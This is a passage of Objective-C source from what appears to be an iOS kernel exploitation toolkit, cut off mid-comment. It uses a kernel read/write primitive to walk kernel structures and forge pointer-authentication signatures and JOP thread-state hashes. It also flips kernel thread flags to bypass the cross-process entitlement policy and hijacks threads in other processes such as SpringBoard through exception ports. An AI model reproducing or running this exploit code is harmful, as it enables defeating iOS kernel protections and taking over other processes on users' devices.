#import "duo_milestone.h"

#import "layout.h"
#import "krw_private.h"

#import <dlfcn.h>
#import <errno.h>
#import <mach/arm/thread_status.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/task_info.h>
#import <mach-o/dyld.h>
#import <objc/runtime.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdatomic.h>
#import <unistd.h>

/* Present in libSystem on iOS, but intentionally omitted from the public SDK. */
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *,
                                      mach_vm_size_t, int);
extern kern_return_t mach_vm_deallocate(vm_map_t, mach_vm_address_t,
                                        mach_vm_size_t);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t,
                                   mach_msg_type_number_t);
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t,
                                            mach_vm_size_t,
                                            mach_vm_address_t,
                                            mach_vm_size_t *);

static NSString *const KRWDuoRCErrorDomain = @"com.0xjohnny.krw.duo-rc";

static const uint64_t kDuoTagMask = 0x0f00000000000000ULL;
static const uint64_t kDuoUserVAMask = 0x7fffffffffULL;

enum {
    RCASTGuard = 0x1000,
    RCOSReasonGuard = 23,
    RCThreadInMachException = 0x8000,
    RCArmMachineThreadDisableUserJOP = 0x1,
    RCArmThreadState64NoPtrauth = 0x1,
    RCArmThreadState64IBSignedLR = 0x2,
    RCArmThreadState64KernelSignedPC = 0x4,
    RCArmThreadState64KernelSignedLR = 0x8,
};

typedef struct {
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t flags;
} RCDuoThreadState;

typedef struct {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint32_t flavor;
    uint32_t oldStateCount;
    RCDuoThreadState state;
    uint64_t padding[2];
} RCDuoExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
    uint32_t flavor;
    uint32_t newStateCount;
    RCDuoThreadState state;
} RCDuoExceptionReply;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t thread;
    mach_msg_port_descriptor_t task;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint64_t padding[2];
} RCDuoDefaultExceptionMessage;

_Static_assert(sizeof(RCDuoThreadState) == 0x110,
               "unexpected ARM_THREAD_STATE64 layout");
_Static_assert(sizeof(RCDuoExceptionMessage) == 0x160,
               "unexpected exception message layout");
_Static_assert(sizeof(RCDuoExceptionReply) == 0x13c,
               "unexpected exception reply layout");
_Static_assert(offsetof(RCDuoDefaultExceptionMessage, code) == 0x44,
               "unexpected mach_exception_raise request layout");
_Static_assert(sizeof(RCDuoDefaultExceptionMessage) == 0x64,
               "unexpected mach_exception_raise request size");
static _Atomic int gRCDuoHelperExited;
static _Atomic int gRCDuoHelperResult;
static RCDuoWorkerIO *gRCDuoWorkerIO;
static BOOL gRCDuoWorkerIOQuarantined;

static void RCLog(krw_log_block_t logger, NSString *format, ...);
static NSError *RCError(NSInteger code, NSString *message);

/*
 * The forged mutex owner must also be the thread that performs the real
 * lock/unlock wake. lck_mtx_lock_slow only carries the waiter
 * bit into the acquired lock when the current thread matches the turnstile
 * inheritor.  A different caller can therefore clear an ownerless lock
 * without waking the parked TRO helper.
 *
 * Keep this thread entirely in userspace between publishing its port and the
 * controller's wake command.  In particular, the controller thread remains
 * free to block receiving the autonomous worker result without creating the
 * run-64 turnstile cycle.
 */
typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic int result;
    mach_port_t dummyThread;
    mach_port_t exceptionPort;
} RCDuoMutexWakeContext;

enum {
    RCDuoMutexWakeStarting = 0,
    RCDuoMutexWakeReady = 1,
    RCDuoMutexWakeRun = 2,
    RCDuoMutexWakeDone = 3,
    RCDuoMutexWakeCancel = 4,
    RCDuoMutexWakeCancelled = 5,
};

typedef struct {
    uint64_t savedState;
    uint64_t pc;
    uint64_t cpsr;
    uint64_t lr;
    uint64_t x16;
    uint64_t x17;
} RCDuoJOPHashInputs;

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic uint64_t first;
    _Atomic uint64_t firstModifier;
    _Atomic uint64_t second;
    _Atomic uint64_t secondModifier;
    _Atomic uint64_t signedFirst;
    _Atomic uint64_t signedSecond;
    BOOL computeJOPHashes;
    RCDuoJOPHashInputs originalHashInputs;
    RCDuoJOPHashInputs redirectedHashInputs;
    uint64_t originalJOPHash;
    uint64_t redirectedJOPHash;
} RCDuoCoopPACContext;

typedef struct {
    mach_port_t thread;
    mach_port_t exceptionPort;
    void *stack;
    RCDuoCoopPACContext *cooperative;
    uint64_t kernelThread;
    uint64_t originalOptions;
    volatile uint64_t signedValues[2];
    BOOL expectDifferent;
    BOOL cooperativeCreated;
    BOOL optionsMarked;
    BOOL resumed;
    uint32_t localSharedCacheSlide;
    uint32_t targetSharedCacheSlide;
} RCDuoPACSigner;

static void RCInitializePACSigner(RCDuoPACSigner *signer);
static void RCDestroyPACSigner(RCDuoPACSigner *signer);
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error);
static BOOL RCExecutePACSigner(RCDuoPACSigner *signer,
                               uint64_t first, uint64_t firstModifier,
                               uint64_t second, uint64_t secondModifier,
                               uint64_t *signedFirst,
                               uint64_t *signedSecond,
                               NSError **error);
static void RCDuoHelperExitTrampoline(void *rawResult) {
    atomic_store_explicit(&gRCDuoHelperResult, (int)(uintptr_t)rawResult,
                          memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperExited, 1, memory_order_release);
    pthread_exit(rawResult);
}

static void *RCDuoMutexWakeThread(void *rawContext) {
    RCDuoMutexWakeContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    int starting = RCDuoMutexWakeStarting;
    if (!atomic_compare_exchange_strong_explicit(
            &context->phase, &starting, RCDuoMutexWakeReady,
            memory_order_release, memory_order_acquire)) {
        atomic_store_explicit(&context->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled,
                              memory_order_release);
        return NULL;
    }
    int phase = RCDuoMutexWakeReady;
    while (phase == RCDuoMutexWakeReady) {
        __asm__ volatile("yield");
        phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    }
    if (phase == RCDuoMutexWakeRun) {
        kern_return_t kr = thread_set_exception_ports(
            context->dummyThread, 0, context->exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
        atomic_store_explicit(&context->result, kr, memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeDone,
                              memory_order_release);
    } else {
        atomic_store_explicit(&context->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled,
                              memory_order_release);
    }
    return NULL;
}

static BOOL RCDuoIssueMutexWake(RCDuoMutexWakeContext *context,
                                BOOL *wakeThreadReleased,
                                krw_log_block_t logger, NSError **error) {
    if (!context ||
        atomic_load_explicit(&context->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady) {
        if (error && !*error)
            *error = RCError(54, @"dedicated mutex wake thread was not ready");
        return NO;
    }
    RCLog(logger, @"RC DUO IO phase=mutex-wake state=begin owner=dedicated-thread");
    atomic_store_explicit(&context->phase, RCDuoMutexWakeRun,
                          memory_order_release);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&context->phase, memory_order_acquire) ==
            RCDuoMutexWakeDone) break;
        usleep(10000);
    }
    int phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    int kr = atomic_load_explicit(&context->result, memory_order_relaxed);
    BOOL released = phase == RCDuoMutexWakeDone;
    if (wakeThreadReleased) *wakeThreadReleased = released;
    RCLog(logger,
        @"RC DUO IO phase=mutex-wake state=done result=0x%x released=%d",
        kr, released);
    if (!released || kr != KERN_SUCCESS) {
        if (error && !*error) *error = RCError(54, [NSString stringWithFormat:
            @"dedicated dummy mutex wake failed: released=%d result=0x%x",
            released, kr]);
        return NO;
    }
    return YES;
}

BOOL krw_duo_remotecall_milestone_is_supported(void) {
    return KRWDuoRemoteCallOffsetsForCurrentTarget() != NULL;
}

static void RCLog(krw_log_block_t logger, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    fprintf(stderr, "%s\n", line.UTF8String ?: "RC DUO log encoding failed");
    if (logger) logger(line);
}

static NSError *RCError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:KRWDuoRCErrorDomain code:code
                            userInfo:@{NSLocalizedDescriptionKey: message}];
}

BOOL krw_duo_attach_worker_io(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !krw_is_ready() ||
        !krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(69, @"worker I/O is not connected");
        return NO;
    }
    KRWInfo info = krw_info();
    if (io->slide != info.kernelSlide || io->base != info.kernelBase ||
        gRCDuoWorkerIO != NULL) {
        if (error) *error = RCError(70,
            @"worker I/O boot identity mismatched or already attached");
        return NO;
    }
    gRCDuoWorkerIO = io;
    return YES;
}

void krw_duo_detach_worker_io(void) {
    gRCDuoWorkerIO = NULL;
}

BOOL krw_duo_worker_io_quarantined(void) {
    return gRCDuoWorkerIOQuarantined;
}

static BOOL RCRead(uint64_t address, void *value, size_t size,
                   NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIORead(gRCDuoWorkerIO, address, value, size,
                              &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kreadbuf(address, value, size);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ read at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCRead64(uint64_t address, uint64_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCRead32(uint64_t address, uint32_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCReadSessionBegin(NSError **error, NSString *label) {
    // A 42-bit RemoteCall stays on the verified socket after initialization.
    // Opening the bulk session would reactivate ANE and can replace an MTE
    // allocation tag before the kernel next dereferences that object.
    if (krw_uses_socket_carrier()) return YES;
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOReadSessionBegin(gRCDuoWorkerIO,
                                          &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read-session begin failed: %@", label,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kread_bulk_session_begin();
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCError(status, [NSString stringWithFormat:
        @"%@ read-session begin failed: %@", label,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

static BOOL RCReadSessionEnd(NSError **error, NSString *label) {
    if (krw_uses_socket_carrier()) return YES;
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOReadSessionEnd(gRCDuoWorkerIO,
                                        &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read-session end failed: %@", label,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kread_bulk_session_end();
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCError(status, [NSString stringWithFormat:
        @"%@ read-session end failed: %@", label,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

static BOOL RCWrite64(uint64_t address, uint64_t value,
                      NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOWrite64(gRCDuoWorkerIO, address, value,
                                 &workerError)) return YES;
        if (error) *error = RCError(72, [NSString stringWithFormat:
            @"%@ worker write at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    // The null-port helper consumes its socket worker before this final
    // restore. The main KRW context still owns the same socket carrier. Use
    // its exact 8-byte store directly instead of first asking for an ANE bulk
    // session that a 42-bit MTE run intentionally never opened.
    int status = krw_uses_socket_carrier() ?
        krw_kwrite64_exact(address, value) :
        krw_kwrite64_observed(address, value);
    if (status == KRWStatusNotReady && !krw_uses_socket_carrier())
        status = krw_kwrite64_exact(address, value);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCWriteMonotonicMax64(uint64_t address, uint64_t value,
                                  NSError **error, NSString *label) {
    // The socket writes the complete caller-supplied word. All Duo call sites
    // compute that word from a live snapshot, so no unsigned-max ANE load is
    // needed after the socket becomes active.
    if (krw_uses_socket_carrier()) {
        if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
            NSError *workerError = nil;
            if (RCDuoWorkerIOWrite64(gRCDuoWorkerIO, address, value,
                                     &workerError)) return YES;
            if (error) *error = RCError(73, [NSString stringWithFormat:
                @"%@ worker exact write at 0x%016llx failed: %@", label,
                address, workerError.localizedDescription ?: @"unknown"]);
            return NO;
        }
        int exact = krw_kwrite64_exact(address, value);
        if (exact == KRWStatusOK) return YES;
        if (error) *error = RCError(exact, [NSString stringWithFormat:
            @"%@ exact write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
        return NO;
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOMax64(gRCDuoWorkerIO, address, value,
                               &workerError)) return YES;
        if (error) *error = RCError(73, [NSString stringWithFormat:
            @"%@ worker max write at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kmax64(address, value);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCQuiesceTransport(uint32_t timeoutMs, krw_log_block_t logger,
                               NSError **error, NSString *phase) {
    RCLog(logger,
          @"RC DUO IO phase=transport-quiesce state=begin label=%@ timeout_ms=%u",
          phase, timeoutMs);
    NSError *workerError = nil;
    int status = gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0 ?
        (RCDuoWorkerIOQuiesce(gRCDuoWorkerIO, &workerError) ?
            KRWStatusOK : KRWStatusPrimitiveFailed) :
        krw_transport_quiesce(timeoutMs);
    if (status != KRWStatusOK) {
        if (error) {
            *error = RCError(status, [NSString stringWithFormat:
                @"transport quiesce %@ failed: %@", phase,
                workerError.localizedDescription ?:
                    (krw_last_error().length ? krw_last_error() :
                        @"unknown error")]);
        }
        RCLog(logger,
              @"RC DUO IO phase=transport-quiesce state=failed label=%@ error=%@",
              phase, krw_last_error().length ? krw_last_error() : @"unknown");
        return NO;
    }
    RCLog(logger,
          @"RC DUO IO phase=transport-quiesce state=done label=%@",
          phase);
    return YES;
}

static uint32_t RCKernelVABits(void) {
    const KRWDuoRemoteCallOffsets *o =
        KRWDuoRemoteCallOffsetsForCurrentTarget();
    return o ? o->kernel_va_bits : 0;
}

static uint64_t RCCanonicalize(uint64_t value) {
    uint32_t bits = RCKernelVABits();
    if (bits != 39 && bits != 42) return 0;
    uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t sign = UINT64_C(1) << (bits - 1);
    value &= mask;
    if (value & sign) value |= ~mask;
    return value;
}

static BOOL RCIsKernelPointer(uint64_t value) {
    uint32_t bits = RCKernelVABits();
    uint64_t canonical = RCCanonicalize(value);
    if (!canonical) return NO;
    uint64_t top = canonical >> 32;
    return bits == 39 ?
        top >= UINT64_C(0xffffffc0) && top <= UINT64_C(0xfffffff0) :
        top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffeff);
}

static uint64_t RCPointerForAccess(uint64_t raw) {
    uint64_t canonical = RCCanonicalize(raw);
    return RCKernelVABits() == 42 ?
        (canonical & ~kDuoTagMask) | (raw & kDuoTagMask) : canonical;
}

static uint64_t RCDecodeSMRPointer(uint64_t raw) {
    uint32_t bits = RCKernelVABits();
    if (bits == 39) {
        uint64_t value = RCCanonicalize(raw);
        const uint64_t smrBit = UINT64_C(2) << 37;
        const uint64_t compact = UINT64_C(0xffffffffffffc000) & ~smrBit;
        const uint64_t pointer = UINT64_C(0xffffffffffffffe0) & ~smrBit;
        if ((value & smrBit) == 0) {
            if (value) value = (value & compact) | smrBit;
        } else {
            value = (value & pointer) | smrBit;
        }
        return RCCanonicalize(value);
    }
    uint64_t mask = (UINT64_C(1) << 42) - 1;
    uint64_t sign = UINT64_C(1) << 41;
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~UINT64_C(0x3fff) & ~sign) | sign;
    } else {
        value &= ~UINT64_C(0x1f);
    }
    uint64_t canonical = RCCanonicalize(value);
    return (canonical & ~kDuoTagMask) | (raw & kDuoTagMask);
}

static BOOL RCReadPointer(uint64_t address, uint64_t *value,
                          NSError **error, NSString *label) {
    uint64_t raw = 0;
    if (!RCRead64(address, &raw, error, label)) return NO;
    uint64_t resolved = RCPointerForAccess(raw);
    if (!RCIsKernelPointer(resolved)) {
        if (error) *error = RCError(20, [NSString stringWithFormat:
            @"%@ contained invalid pointer 0x%016llx", label, raw]);
        return NO;
    }
    *value = resolved;
    return YES;
}

/*
 * thread_ro points at an allocated array of exception_action objects. XNU
 * keeps that array for the thread's lifetime, even after a null-port update.
 * Each selected mask bit chooses one entry. The exact kernel resolver supplies
 * the entry size in bytes, and the first 8-byte field is the signed port
 * pointer. A cleared entry has a raw zero port. Preserve a 42-bit allocation
 * tag on the array address when the socket worker reads those fields.
 */
static BOOL RCExceptionActionPortsAreClear(
    uint64_t rawActions, exception_mask_t masks, uint32_t actionSize,
    BOOL *portsClear, NSError **error, NSString *label) {
    if (!portsClear) {
        if (error) *error = RCError(170,
            @"missing exception-action state output");
        return NO;
    }
    *portsClear = NO;
    if (rawActions == 0) {
        *portsClear = YES;
        return YES;
    }
    uint64_t actions = RCPointerForAccess(rawActions);
    if (!RCIsKernelPointer(actions) || actionSize < sizeof(uint64_t) ||
        actionSize > 0x80 || (actionSize & 7u)) {
        if (error) *error = RCError(170, [NSString stringWithFormat:
            @"%@ has an invalid action array or entry size", label]);
        return NO;
    }
    for (unsigned type = 1; type < 32; ++type) {
        if (!(masks & (UINT32_C(1) << type))) continue;
        uint64_t port = 0;
        uint64_t offset = (uint64_t)type * actionSize;
        uint64_t address = 0;
        if (__builtin_add_overflow(actions, offset, &address) ||
            !RCRead64(address, &port, error,
                      [NSString stringWithFormat:
                          @"%@ action[%u] port", label, type])) {
            if (error && !*error) *error = RCError(170,
                @"exception-action address overflow");
            return NO;
        }
        if (port != 0) return YES;
    }
    *portsClear = YES;
    return YES;
}

static BOOL RCResolveProcByPID(pid_t wanted, uint64_t slide,
                               uint64_t *procOut, NSError **error) {
    (void)slide;
    NSString *reason = nil;
    if (RCDemoResolveProcByPID(wanted, procOut, &reason)) return YES;
    if (error) *error = RCError(24, reason ?: @"PID lookup failed");
    return NO;
}

static BOOL RCResolveProcByName(const char *wanted, uint64_t slide,
                                uint64_t *procOut, pid_t *pidOut,
                                NSError **error) {
    pid_t pid = RCDemoPIDForName(wanted);
    if (pid <= 1 || !RCResolveProcByPID(pid, slide, procOut, error)) {
        if (error && !*error) *error = RCError(24,
            [NSString stringWithFormat:@"process %s was not found", wanted]);
        return NO;
    }
    if (pidOut) *pidOut = pid;
    return YES;
}

static pid_t RCTargetPIDFromArguments(void) {
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [arguments indexOfObject:@"--rc-target-pid"];
    if (index == NSNotFound || index + 1 >= arguments.count) return -1;
    NSInteger value = arguments[index + 1].integerValue;
    return value > 1 && value <= INT32_MAX ? (pid_t)value : -1;
}

static BOOL RCResolvePortKobject(uint64_t selfTask, mach_port_t name,
                                 uint64_t *threadOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0;
    if (!RCReadPointer(selfTask + o->task_itk_space, &space, error,
                       @"task.itk_space")) return NO;
    uint64_t rawTable = 0;
    if (!RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint64_t port = 0;
    if (!RCReadPointer(entry + o->ipc_entry_object, &port, error,
                       @"ipc_entry.ie_object")) return NO;
    uint64_t rawKobject = 0;
    if (!RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"ipc_port.ip_kobject")) return NO;
    uint64_t thread = RCPointerForAccess(rawKobject);
    if (!RCIsKernelPointer(thread)) {
        if (error) *error = RCError(29, @"invalid thread kobject");
        return NO;
    }
    *threadOut = thread;
    return YES;
}

static mach_port_t RCCreateExceptionPort(NSError **error) {
    mach_port_options_t options = {0};
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0,
                                           &port);
    if (kr != KERN_SUCCESS && error) {
        *error = RCError(30, [NSString stringWithFormat:
            @"mach_port_construct failed: 0x%x", kr]);
    }
    return kr == KERN_SUCCESS ? port : MACH_PORT_NULL;
}

static void RCDestroyPort(mach_port_t port) {
    if (MACH_PORT_VALID(port))
        mach_port_destruct(mach_task_self(), port, 0, 0);
}

static BOOL RCWaitException(mach_port_t port, RCDuoExceptionMessage *message,
                            mach_msg_timeout_t timeout, NSError **error,
                            NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head,
        options, 0, sizeof(*message), port, timeout,
        MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(31, [NSString stringWithFormat:
        @"%@ exception wait failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCReplyException(RCDuoExceptionMessage *message,
                             const RCDuoThreadState *state,
                             NSError **error, NSString *label) {
    RCDuoExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *state;
    kern_return_t kr = mach_msg((mach_msg_header_t *)(void *)&reply,
        MACH_SEND_MSG, sizeof(reply), 0, MACH_PORT_NULL,
        MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(32, [NSString stringWithFormat:
        @"%@ exception reply failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCExceptionIsInjectedGuard(const RCDuoExceptionMessage *message,
                                       uint64_t guardCode) {
    if (!message || message->exception != EXC_GUARD ||
        message->codeCount < 1) return NO;
    uint64_t observed = message->code[0];
    return observed == guardCode ||
        ((observed >> 61) == GUARD_TYPE_MACH_PORT &&
         (observed & UINT64_C(0xffffffff)) == UINT64_C(0xf503));
}

__attribute__((naked, noinline))
static void RCDuoPACPairGadget(void) {
    __asm__ volatile(
        ".long 0xdac10230\n" /* pacia x16, x17 */
        ".long 0xdac102b4\n" /* pacia x20, x21 */
        "str x16, [x22]\n"
        "str x20, [x22, #8]\n"
        ".long 0xaa1003e0\n" /* mov x0, x16 */
        "ret\n");
}

__attribute__((naked, noinline))
static void RCDuoPACReturnTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

static uint64_t RCLocalPACIA(uint64_t value, uint64_t modifier) {
    uint64_t result = value & kDuoUserVAMask;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac10230\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static BOOL RCDyldSlideForAddress(const void *address, intptr_t *slideOut) {
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t index = 0; index < imageCount; ++index) {
        if ((const void *)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

/*
 * A failed signal handler can make every cached proc/thread pointer stale.
 * The old park probe polled thread->machine.user_state after delivery; when
 * SpringBoard rejected the handler and restarted, that read crossed the
 * freed thread's new MTE tag and panicked the kernel.  This proof deliberately
 * has no target read after arming.  Before the first write it verifies the
 * live PACIA0 signal-pointer convention locally and forces the signer through
 * a stop/resume so the sampled target key is loaded by a context switch.
 */
/* Mirror the ml_sign_thread_state PACGA chain. */
static uint64_t RCLocalPACGA(uint64_t value, uint64_t modifier) {
    uint64_t result = value;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0x9ad13210\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static uint64_t RCComputeThreadStateJOPHash(
    const RCDuoJOPHashInputs *inputs) {
    uint64_t cpsr = inputs->cpsr;
    if ((cpsr & UINT64_C(0xc)) == 0)
        cpsr &= ~UINT64_C(0x20000000);

    uint64_t chain = RCLocalPACGA(
        (inputs->savedState << 4) | UINT64_C(2), inputs->pc);
    uint64_t binding = inputs->pc << 2;
    binding = (binding & ~UINT64_C(3)) | ((cpsr >> 2) & 3);
    binding = (binding << 3) | UINT64_C(2);

    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, cpsr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->lr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->x16);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    return RCLocalPACGA(chain, inputs->x17);
}

BOOL krw_duo_pac_self_test(uint64_t *signedValue, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall PAC self-test requires a resolved Duo layout");
        return NO;
    }
    uint64_t value = UINT64_C(0x401);
    uint64_t signedPointer = RCLocalPACIA(
        value, UINT64_C(0x7481000000000000));
    if (signedValue) *signedValue = signedPointer;
    if ((signedPointer & kDuoUserVAMask) == value &&
        signedPointer != value) return YES;
    if (error) *error = RCError(69, [NSString stringWithFormat:
        @"PACIA produced no signature in this process: 0x%016llx",
        signedPointer]);
    return NO;
}

static uint64_t RCBlendDiscriminator(uint32_t flags,
                                     uint64_t discriminator);

static BOOL RCSetThreadState(mach_port_t machThread, uint64_t kernelThread,
                             RCDuoThreadState *state, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t options = 0;
    if (!RCReadSessionBegin(error, @"helper options")) return NO;
    BOOL optionsRead = RCRead64(kernelThread + o->thread_options, &options,
                                error, @"helper thread options");
    NSError *sessionError = nil;
    BOOL sessionEnded = RCReadSessionEnd(&sessionError, @"helper options");
    if (!optionsRead) return NO;
    if (!sessionEnded) {
        if (error) *error = sessionError;
        return NO;
    }
    uint64_t marked = options | RCThreadInMachException;
    if (!RCWrite64(kernelThread + o->thread_options, marked, error,
                   @"helper TH_IN_MACH_EXCEPTION")) return NO;
    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64,
        (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    NSError *restoreError = nil;
    BOOL restored = RCWrite64(kernelThread + o->thread_options, options,
                              &restoreError, @"helper thread options restore");
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!restored) {
        if (error) *error = restoreError;
        return NO;
    }
    return YES;
}

/*
 * exception_deliver() marks the target TH_IN_MACH_EXCEPTION before invoking a
 * state-style handler. thread_set_state_allowed() applies the
 * cross-process entitlement policy only while that bit is set.  Clearing it
